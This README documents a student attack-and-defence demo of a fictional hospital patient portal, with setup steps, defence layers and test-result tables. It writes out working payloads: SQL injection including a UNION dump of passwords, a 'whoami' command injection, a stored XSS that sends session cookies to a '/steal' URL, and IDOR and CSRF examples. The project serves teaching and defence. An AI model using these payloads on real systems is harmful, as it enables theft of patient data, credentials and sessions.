# St Aurelia Patient Portal: attack and defense demo (A2)

A small hospital patient portal (Flask + SQLite) that runs in two modes:

* **vulnerable**: all defensive layers off. Four real vulnerabilities can be exploited.
* **secure**: five defense-in-depth layers (L1 to L5) on. The same payloads are blocked, neutralised or logged.

`attacks.py` fires every payload at both modes and prints a results table that can go straight into Section 4 of the report.

> **Localhost only.** The server binds to `127.0.0.1` and `attacks.py` refuses any other host. Never deploy vulnerable mode, and never point the attack script at a system you do not own. All patients and numbers are fictional.

> **AI assistance.** The code in this folder was written with the help of an AI assistant (Claude, Anthropic) and was reviewed, run and tested by the student. This is declared in the AI usage form and in Appendix D of the report.

---

## 1. Setup (once)

Needs Python 3.10 or newer.

**Windows (PowerShell or cmd)**
```bat
cd a2-demo
py -3 -m venv venv
venv\Scripts\activate
pip install -r requirements.txt
```

**macOS / Linux**
```bash
cd a2-demo
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```

## 2. Run everything with one command

```bash
python attacks.py              # starts both servers, runs TC1-TC9, prints the table, stops the servers
python attacks.py --ablation   # same, then re-runs secure mode with layers switched off
```
On Windows you can also double-click `run_attacks.bat`.

Output files (for the report):

| File | Use |
|---|---|
| `results/test_results.md` / `.csv` | Table 4 (attack test results) incl. log evidence and latency overhead |
| `results/ablation.md` | Proof of defense in depth: which layer still stops each attack when another one is removed |
| `logs/security_5002.log` | JSON-lines security log of the secure server (L5 evidence), hash-chained; check it with `python tools/verify_log.py --tamper-test` |

## 3. Run the servers yourself (for the live browser demo)

Two terminals, or double-click `start_servers.bat` on Windows:
```bash
python app.py --mode vulnerable          # http://127.0.0.1:5001  (red banner)
python app.py --mode secure              # http://127.0.0.1:5002  (green banner)
python app.py --mode secure --port 5003 --disable L3   # optional: one layer off (orange banner)
```
The secure terminal prints every security event in colour as it happens (yellow = blocked, cyan = detected, red = alert). To fire the scripted attacks at these running servers use `python attacks.py --attach`.

The database is rebuilt every time a server starts, so each demo begins from the same state. After `attacks.py` has run the brute-force test, the secure server refuses logins from your machine for 60 seconds (that is the rate limit working), so wait a minute before logging in by hand.

### Demo accounts

| User | Password | Role | Owns |
|---|---|---|---|
| dr_tran | tran123 | doctor | patients P001 Alice, P003 Chloe |
| dr_patel | patel123 | doctor | patients P002 Bob, P004 Dana |
| alice | alice123 | patient | record /records/1 |
| bob | bob123 | patient | record /records/2 |

In secure mode the two doctors also need a one-time code (TOTP, the L3 second factor). Run `python tools/totp_code.py dr_tran` in another terminal to see the current code; it stands in for the doctor's authenticator app. The tool also prints an `otpauth://` URI you can add to a real authenticator app on your phone. A wrong code counts towards the same lockout as a wrong password.

### Payloads to type in the browser

TC8 (`x' OR name LIKE '%` in the search box) shows a payload that passes the L1 blocklist and is stopped only by L3.

TC9 (stolen password): sign in as `dr_tran / tran123` on both servers. The vulnerable portal opens the dashboard; the secure portal asks for the one-time code, and a guessed code is rejected and logged.


| # | Attack | Log in as | Where | Payload | Vulnerable result |
|---|---|---|---|---|---|
| A1 | SQL injection | dr_tran | Search patients | `' OR '1'='1' --` | Shows Dr Patel's patients too |
| A1 | SQL injection (UNION) | dr_tran | Search patients | `x' UNION SELECT id, username, password, role, display_name FROM users --` | Lists every username and plaintext password |
| A2 | OS command injection | dr_tran | Export lab results | `P001 & echo CMD_INJECTION_OK & whoami` | Server prints the OS account it runs as |
| A3 | Stored XSS | alice, then dr_tran | Alice's record, "Add a note" | `<script>alert('Stolen: ' + document.cookie)</script>` | Popup with the doctor's session cookie when Dr Tran opens /records/1 |
| A4 | IDOR | alice | Address bar | `http://127.0.0.1:5001/records/2` | Alice sees Bob's diagnosis and Medicare number |

`&` chains commands in both Windows `cmd` and Unix `sh`, so the A2 payload works on either OS.

## 4. Defense-in-depth layers and where they are in the code

| Layer | Controls | Code |
|---|---|---|
| L1 Perimeter | Rate limit (600 req/min/IP, 5 failed logins/min/IP), security headers (X-Frame-Options, nosniff, Referrer-Policy, Cache-Control no-store), HttpOnly + SameSite=Strict session cookie, WAF-style blocklist for SQL/shell patterns | `layers.py` (`RateLimiter`, `SECURITY_HEADERS`, `waf_check`), `app.py` `pipeline()` |
| L2 Presentation | Jinja2 auto-escaping of notes, Content-Security-Policy (`script-src 'self'`), CSRF token on every POST | `templates/record.html`, `layers.py` (`CSP`, `csrf_token`, `csrf_valid`) |
| L3 Application | Allowlist validation, parameterised SQL, `subprocess.run([...], shell=False)`, authorisation check on records/notes/export, TOTP second factor (RFC 6238) for doctor accounts | `app.py` routes `search`, `export`, `record`, `add_note`, `mfa`, `can_access_patient()`; `otp.py` |
| L4 Data | Read-only, least-privilege DB connection for search (SQLite authorizer allows only the 6 directory columns), AES-256-GCM encryption of Medicare number and diagnosis (patient id as associated data), scrypt password hashes (Werkzeug default) | `db.py` (`connect_search_readonly`, `PIICipher`, `init_db`) |
| L5 Monitoring | JSON-lines security log with an HMAC-SHA256 hash chain (editing, deleting or reordering a line is detected), coloured console alerts, ATTACK_CAMPAIGN alert at 3+ events from one IP in 60 s, IDOR and password-only doctor login detection that work even if L3 fails | `layers.py` (`SecurityMonitor`, `verify_chain`), `tools/verify_log.py`, `*_SUSPECTED` / `PRIVILEGED_LOGIN_WITHOUT_MFA` events in `app.py` |

Every control is wrapped in `if layers.on("Lx")`, so the report can show the vulnerable and secure lines side by side, and `--disable` can prove each layer's contribution.

## 5. Results from a test run

Run on 20 Dec 2026 (Linux, Python 3.13). Latency varies between runs and machines (+0.8 to +1.8 ms in our runs). TC7 locks out after 4 guesses here because the wrong one-time code in TC9 already counted towards the limit of 5.

| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |
|---|---|---|---|---|---|---|
| TC1 | A1 SQLi (tautology) | `' OR '1'='1' --` | EXPLOITED: listed another doctor's patients (Bob Nguyen, Dana Lee) | BLOCKED: HTTP 403, no extra rows | L1 | - |
| TC2 | A1 SQLi (UNION) | `x' UNION SELECT id, username, password, role, display_name FROM users --` | EXPLOITED: dumped users table: usernames + plaintext passwords | BLOCKED: HTTP 403, users table not returned | L1 | - |
| TC3 | A2 OS command inj. | `P001 & echo CMD_INJECTION_OK & whoami` | EXPLOITED: server ran attacker command (whoami -> root) | BLOCKED: HTTP 403, command not executed | L1 | L5 |
| TC4 | A3 Stored XSS | `<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>` | EXPLOITED: script runs in the doctor's browser | BLOCKED: note rejected, HTTP 400 | L3 | L5 |
| TC5 | A4 IDOR | `GET /records/2 as alice (owns /records/1)` | EXPLOITED: Alice read Bob's record (diagnosis visible) | BLOCKED: HTTP 403 | L3 | - |
| TC6 | Extra: CSRF | `Forged by evil.example (POST, no token)` | EXPLOITED: note saved without a CSRF token | BLOCKED: HTTP 400, note not saved | L2 | - |
| TC7 | Extra: brute force | `8 wrong passwords for dr_tran` | EXPLOITED: 8 password guesses accepted with no throttling | BLOCKED: locked out after 4 failed guesses (HTTP 429) | L1 | L5 |
| TC8 | A1 SQLi (WAF bypass) | `x' OR name LIKE '%` | EXPLOITED: listed another doctor's patients despite the WAF | BLOCKED: HTTP 400, no extra rows | L3 | L5 |
| TC9 | Extra: stolen password | `dr_tran / tran123 (leaked), no phone` | EXPLOITED: signed in as Dr Tran with the password alone | BLOCKED: password accepted, but the one-time code was required and the guess failed | L3 | - |

Median latency of a normal search request (40 requests): vulnerable 2.1 ms, secure 3.2 ms, overhead +1.2 ms.

Security log integrity (L5 hash chain): 29 entries, chain intact. After changing the user name on one blocked event: detected (line 3 (SQLI_PATTERN): MAC mismatch - this line was edited).

Layer ablation (`python attacks.py --ablation`):

| Test | All layers on | L1 off | L2 off | L3 off | L4 off | L5 off | L1+L3 off |
|---|---|---|---|---|---|---|---|
| TC1 A1 SQLi (tautology) | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC2 A1 SQLi (UNION) | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | BLOCKED L4 |
| TC3 A2 OS command inj. | BLOCKED L1 | BLOCKED L3 | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC4 A3 Stored XSS | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | NEUTRAL L2 | BLOCKED L3 | BLOCKED (no log) | NEUTRAL L2 |
| TC5 A4 IDOR | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC6 Extra: CSRF | BLOCKED L2 | BLOCKED L2 | EXPLOIT | BLOCKED L2 | BLOCKED L2 | BLOCKED (no log) | BLOCKED L2 |
| TC7 Extra: brute force | BLOCKED L1 | EXPLOIT (det L5) | BLOCKED L1 | BLOCKED L1 | BLOCKED L1 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC8 A1 SQLi (WAF bypass) | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |
| TC9 Extra: stolen password | BLOCKED L3 | BLOCKED L3 | BLOCKED L3 | EXPLOIT (det L5) | BLOCKED L3 | BLOCKED (no log) | EXPLOIT (det L5) |

BLOCKED Lx = stopped first by layer x; NEUTRAL = stored but rendered harmless; EXPLOIT (det L5) = attack worked but monitoring raised an alert; (no log) = blocked but L5 is off, so nothing records which layer stopped it.
TC6 with L2 off: a real browser would still refuse to send the Strict SameSite cookie cross-site (L1); this script cannot simulate a browser, so it reports the worst case.

What the ablation shows: with L1 off, L3 still blocks SQLi and command injection; with L3 off, L1 still blocks them and L2 still neutralises XSS; with both L1 and L3 off, L4 still stops the UNION credential dump and L5 still raises alerts for everything else. IDOR, the WAF-bypass payload (TC8) and the stolen password (TC9) depend on one preventive control in L3 (authorisation, allowlist, second factor), with L5 as the detective back-up, which is worth discussing honestly in Section 5 of the report.

## 6. Suggested 6 to 7 minute demo

Start both servers (`start_servers.bat`) before recording. Keep the secure terminal visible on one side of the screen.

| Time | What to show |
|---|---|
| 0:00 to 0:40 | The system and the threat model: DFD from Threat Dragon, the four attacks and where they enter |
| 0:40 to 2:40 | **Vulnerable (red banner).** A4: log in as alice, change the URL to /records/2. A3: post the script note, log out, log in as dr_tran, open Alice's record, popup with cookie. A1: search with the UNION payload, passwords appear. A2: export with the `whoami` payload. About 30 s each. |
| 2:40 to 4:00 | **Secure (green banner).** Repeat A4 and A1 in the browser: 403/400 pages, and the yellow and red alerts appearing live in the secure terminal. Open Alice's record to show the escaped text / rejected note. |
| 4:00 to 5:15 | Run `python attacks.py` (about 15 s). Walk through the table: 9/9 exploited vs 9/9 stopped, the log integrity line, the blocking layer and the log line for each. |
| 5:15 to 6:15 | Show `results/ablation.md`: remove one layer and the attack is still stopped by another. This is the defense-in-depth argument. |
| 6:15 to 6:45 | Limits: blocklist WAF can be bypassed, IDOR relies on one control, SQLite has no real DB users, key file next to DB is demo-only. |

## 7. Files

```
a2-demo/
  app.py               Flask app, routes, vulnerable vs secure code paths
  layers.py            L1, L2 and L5 controls (rate limit, headers, WAF, CSP, CSRF, monitor)
  otp.py               TOTP second factor (RFC 6238, standard library only)
  db.py                schema, seed data, AES-GCM field encryption, least-privilege connection (L4)
  tools/export_labs.py the lab export tool called by /export (A2 target)
  tools/totp_code.py   prints the current one-time code for a doctor (stands in for the phone)
  tools/verify_log.py  checks the security log's hash chain; --tamper-test edits a copy to show detection
  templates/, static/  HTML and CSS (no inline scripts, so the CSP can be strict)
  attacks.py           automated attack runner and results table
  THREAT_MODEL.md      DFD elements, flows, trust boundaries, STRIDE table, coverage matrix
  start_servers.bat, run_attacks.bat   Windows shortcuts
```
Generated at run time (safe to delete): `data/` (databases, demo AES key and log key), `logs/`, `exports/`, `results/`.

## 8. Baseline comparison

`python baseline/run_baselines.py . baseline/baseline_results.json` replays TC1-TC9 against five configurations (no defence, WAF only, WAF + monitoring, secure code only, full DiD). Summary in `baseline/baseline_results.md`.

| Test | No defence (vulnerable) | WAF only (L1) | WAF + monitoring (L1+L5) | Secure code only (L3) | Full DiD (L1-L5) |
|---|---|---|---|---|---|
| TC1 A1 SQLi tautology | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC2 A1 SQLi UNION | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC3 A2 OS command inj. | EXPLOITED | BLOCKED | BLOCKED L1 | BLOCKED | BLOCKED L1 |
| TC4 A3 Stored XSS | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC5 A4 IDOR | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC6 A5 CSRF | EXPLOITED | EXPLOITED | EXPLOITED | EXPLOITED | BLOCKED L2 |
| TC7 A6 Brute force | EXPLOITED | BLOCKED | BLOCKED L1 | EXPLOITED | BLOCKED L1 |
| TC8 A1 SQLi WAF-bypass | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| TC9 A6 Stolen password | EXPLOITED | EXPLOITED | EXPLOITED (detected L5) | BLOCKED | BLOCKED L3 |
| **Stopped** | **0/9** | **4/9** | **4/9** | **7/9** | **9/9** |
